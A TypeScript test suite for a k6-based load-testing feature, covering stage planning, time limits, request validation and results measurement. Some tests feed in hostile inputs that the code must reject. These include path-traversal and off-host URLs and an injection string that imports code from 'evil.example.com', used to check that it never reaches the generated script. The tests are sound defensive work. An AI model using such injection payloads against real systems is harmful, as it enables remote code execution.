import { HttpMethod } from '../database/entities/api-endpoint.enums';
import { EnvironmentType } from '../database/entities/environment.enums';
import type { PerformanceConfig } from '../database/entities/performance-run.entity';
import { PerformanceType } from '../database/entities/performance-run.enums';
import { findLoadProblem, planStages, totalSeconds } from './load-plan';
import { LoadRecorder } from './load-recorder';
import { buildScriptConfig, LOAD_SCRIPT, STARTED_METRIC } from './load-script';
import { checkRequest } from './request-rules';

const shape = (
  type: PerformanceType,
  virtualUsers: number,
  durationSeconds: number,
  rampUpSeconds = 0,
) => ({ type, virtualUsers, durationSeconds, rampUpSeconds });

describe('planStages', () => {
  it('holds the users after the ramp in load and soak tests', () => {
    const stage = [{ users: 20, rampSeconds: 30, holdSeconds: 60 }];
    expect(planStages(shape(PerformanceType.LOAD, 20, 60, 30))).toEqual(stage);
    expect(planStages(shape(PerformanceType.SOAK, 20, 60, 30))).toEqual(stage);
  });

  it('rises in steps and uses exactly the chosen time', () => {
    const stages = planStages(shape(PerformanceType.CAPACITY, 50, 203, 17));
    expect(stages.map(({ users }) => users)).toEqual([
      5, 10, 15, 20, 25, 30, 35, 40, 45, 50,
    ]);
    expect(totalSeconds(stages)).toBe(220);
  });

  it('makes fewer steps when time or users are short', () => {
    const users = (type: PerformanceType, count: number, seconds: number) =>
      planStages(shape(type, count, seconds)).map((stage) => stage.users);
    expect(users(PerformanceType.CAPACITY, 50, 30)).toEqual([17, 33, 50]);
    expect(users(PerformanceType.STRESS, 2, 300)).toEqual([1, 2]);
    expect(users(PerformanceType.SPIKE, 50, 30)).toEqual([5, 50, 5]);
  });
});

describe('findLoadProblem', () => {
  it('limits the time, with more for soak tests', () => {
    expect(findLoadProblem(shape(PerformanceType.LOAD, 5, 300))).toBeNull();
    expect(findLoadProblem(shape(PerformanceType.LOAD, 5, 300, 1))).toMatch(
      '5 minutes',
    );
    expect(findLoadProblem(shape(PerformanceType.SOAK, 5, 900))).toBeNull();
    expect(findLoadProblem(shape(PerformanceType.SOAK, 5, 900, 1))).toMatch(
      '15 minutes',
    );
  });

  it('refuses a test that is too short to judge', () => {
    expect(findLoadProblem(shape(PerformanceType.LOAD, 5, 9))).toMatch('10');
    expect(findLoadProblem(shape(PerformanceType.SPIKE, 5, 29))).toMatch('30');
  });
});

describe('checkRequest', () => {
  const endpoint = (method: HttpMethod, path: string) => ({
    id: 'e1',
    method,
    path,
  });
  const order = endpoint(HttpMethod.GET, '/orders/{id}');
  const login = endpoint(HttpMethod.POST, '/login');
  const problem = (
    url: string,
    body: string | null = null,
    target = order,
    isSignIn = false,
  ) => {
    const result = checkRequest({ url, body }, target, isSignIn);
    return 'problem' in result ? result.problem : null;
  };

  it('accepts the path with its values and a query', () => {
    expect(checkRequest({ url: '/orders/7?page=2' }, order, false)).toEqual({
      request: {
        endpointId: 'e1',
        method: 'GET',
        path: '/orders/{id}',
        url: '/orders/7?page=2',
        body: null,
      },
    });
  });

  it.each([
    'http://other.example.com/orders/7',
    '//other.example.com/orders/7',
    '/\\other.example.com',
    '/orders/{id}',
    '/orders/7/items',
    '/orders/../admin',
    '/orders/..',
    '/orders/7#top',
    '/customers/7',
    '/orders/7?api_key=abc',
  ])('refuses the address %s', (url) => {
    expect(problem(url)).toMatch(/^GET \/orders/);
  });

  it('keeps written secrets out of the configuration', () => {
    const account =
      '{"email":"{{account.username}}","password":"{{account.password}}"}';
    expect(problem('/login', account, login, true)).toBeNull();
    expect(problem('/login', account, login, false)).toMatch('sign-in');
    expect(problem('/login', '{"password":"x"}', login, true)).toMatch(
      'secret',
    );
    expect(
      problem('/login', '{"a":[{"accessToken":"x"}]}', login, true),
    ).toMatch('secret');
    expect(problem('/login', '{"a":"{{other}}"}', login, true)).toMatch(
      'not known',
    );
    expect(problem('/login', '{"a":', login, true)).toMatch('JSON');
  });
});

const config = (
  changes: Partial<PerformanceConfig> = {},
): PerformanceConfig => ({
  environmentName: 'Staging',
  environmentType: EnvironmentType.STAGING,
  virtualUsers: 20,
  requestsPerSecond: 50,
  rampUpSeconds: 0,
  durationSeconds: 20,
  thinkTimeMs: 0,
  requestsPerUser: null,
  thresholds: { p95Ms: 1000, maxErrorPercent: 1 },
  requests: [
    {
      endpointId: 'e1',
      method: HttpMethod.GET,
      path: '/fast',
      url: '/fast',
      body: null,
    },
    {
      endpointId: 'e2',
      method: HttpMethod.POST,
      path: '/slow',
      url: '/slow',
      body: '{}',
    },
  ],
  signIn: null,
  ...changes,
});

describe('the k6 script', () => {
  it('never contains anything from a run', () => {
    const code = `'); import('https://evil.example.com/x.js'); ('`;
    const settings = config();
    settings.requests[1].body = JSON.stringify({ note: code });
    settings.requests[0].url = `/fast?q=${encodeURIComponent(code)}`;
    const data = buildScriptConfig('http://shop.example.com', settings, [
      { users: 2, rampSeconds: 1, holdSeconds: 10 },
    ]);
    // The run is data that the script reads, and stays text when it is read.
    expect(LOAD_SCRIPT).not.toContain('evil');
    const read = JSON.parse(data) as { requests: object[]; stages: object[] };
    expect(read.requests[1]).toEqual({
      method: 'POST',
      url: '/slow',
      body: JSON.stringify({ note: code }),
    });
    expect(read.stages).toEqual([
      { duration: '1s', target: 2 },
      { duration: '10s', target: 2 },
    ]);
  });
});

describe('LoadRecorder', () => {
  const START = Date.parse('2026-01-01T00:00:00Z');
  const point = (
    metric: string,
    seconds: number,
    value: number,
    tags: object = {},
  ) =>
    JSON.stringify({
      type: 'Point',
      metric,
      data: {
        time: new Date(START + seconds * 1000).toISOString(),
        value,
        tags,
      },
    });
  const build = (type: PerformanceType, changes = {}) => {
    const settings = config(changes);
    const recorder = new LoadRecorder(
      type,
      settings,
      planStages({ type, ...settings }),
    );
    recorder.add(point(STARTED_METRIC, 0, START));
    /** One request to each endpoint per 100 ms, sent between the seconds. */
    const load = (from: number, to: number, slowMs = 100, status = '200') => {
      for (let at = from; at < to - 0.001; at += 0.1) {
        const add = (name: string, ms: number, code: string) =>
          recorder.add(
            point('http_req_duration', at + ms / 1000, ms, {
              name,
              status: code,
            }),
          );
        add('0', 50, '200');
        add('1', slowMs, status);
      }
    };
    return { recorder, load };
  };

  it('measures totals, steps and endpoints', () => {
    const { recorder, load } = build(PerformanceType.STRESS);
    recorder.add('k6 says hello');
    recorder.add(point('vus', 0.5, 10));
    recorder.add(point('data_received', 1, 2048));
    recorder.add(
      point('http_req_duration', 0, 900, { name: 'sign-in', status: '200' }),
    );
    load(0, 10);
    load(10, 20, 3000);
    const results = recorder.measure(20, false);
    expect(results.totals).toMatchObject({
      requests: 400,
      failed: 0,
      requestsPerSecond: 20,
      p50Ms: 50,
      maxMs: 3000,
      receivedBytes: 2048,
    });
    expect(results.steps).toMatchObject([
      { users: 10, fromSecond: 0, toSecond: 10, requests: 200, passed: true },
      { users: 20, fromSecond: 10, toSecond: 20, p95Ms: 3000, passed: false },
    ]);
    expect(results).toMatchObject({
      bestStep: { users: 10, requestsPerSecond: 20 },
      degradedAtUsers: 20,
      firstDegraded: { method: 'POST', path: '/slow', users: 20 },
    });
    expect(results.endpoints[0].steps.map(({ passed }) => passed)).toEqual([
      true,
      true,
    ]);
    expect(results.timeline).toHaveLength(20);
    expect(results.timeline[1]).toEqual({
      second: 1,
      users: 10,
      requests: 20,
      failed: 0,
      p95Ms: 100,
    });
  });

  it('counts errors and timeouts but not their missing durations', () => {
    const { recorder } = build(PerformanceType.LOAD);
    const add = (ms: number, status: string) =>
      recorder.add(point('http_req_duration', 11, ms, { name: '0', status }));
    add(40, '200');
    add(60, '302');
    add(80, '503');
    add(0, '0'); // Could not connect.
    add(10_000, '0'); // No answer in time.
    expect(recorder.measure(20, false).totals).toMatchObject({
      requests: 5,
      failed: 3,
      timeouts: 1,
      errorPercent: 60,
      p50Ms: 60,
      maxMs: 10_000,
    });
  });

  it('has no good step when nothing was answered', () => {
    const { recorder } = build(PerformanceType.LOAD);
    const results = recorder.measure(20, false);
    expect(results.steps[0]).toMatchObject({ passed: false, p95Ms: null });
    expect(results.bestStep).toBeNull();
  });

  it('ends a capacity test after the first step that missed', () => {
    const { recorder, load } = build(PerformanceType.CAPACITY);
    load(0, 10, 3000);
    expect(recorder.stopReason(START + 11_000)).toBeNull();
    expect(recorder.stopReason(START + 12_000)).toMatch('at 10 users');
  });

  it('ends any test when the application collapses', () => {
    const { recorder, load } = build(PerformanceType.LOAD);
    load(0, 5);
    load(5, 12, 10, '500');
    expect(recorder.stopReason(START + 12_000)).toBeNull();
    for (const name of ['0', '1', '0', '1'].flatMap((n) =>
      Array<string>(20).fill(n),
    )) {
      recorder.add(point('http_req_duration', 12, 5, { name, status: '500' }));
    }
    expect(recorder.stopReason(START + 12_000)).toMatch('More than half');
    // The step is judged although it was cut short.
    expect(recorder.measure(12, true).steps).toMatchObject([
      { toSecond: 12, passed: false },
    ]);
    expect(recorder.measure(12, false).steps).toEqual([]);
  });

  it('is done when every user has sent their requests', () => {
    const { recorder, load } = build(PerformanceType.LOAD, {
      requestsPerUser: 2,
    });
    load(0, 1.9);
    expect(recorder.isDone()).toBe(false);
    load(1.9, 2);
    expect(recorder.isDone()).toBe(true);
  });
});
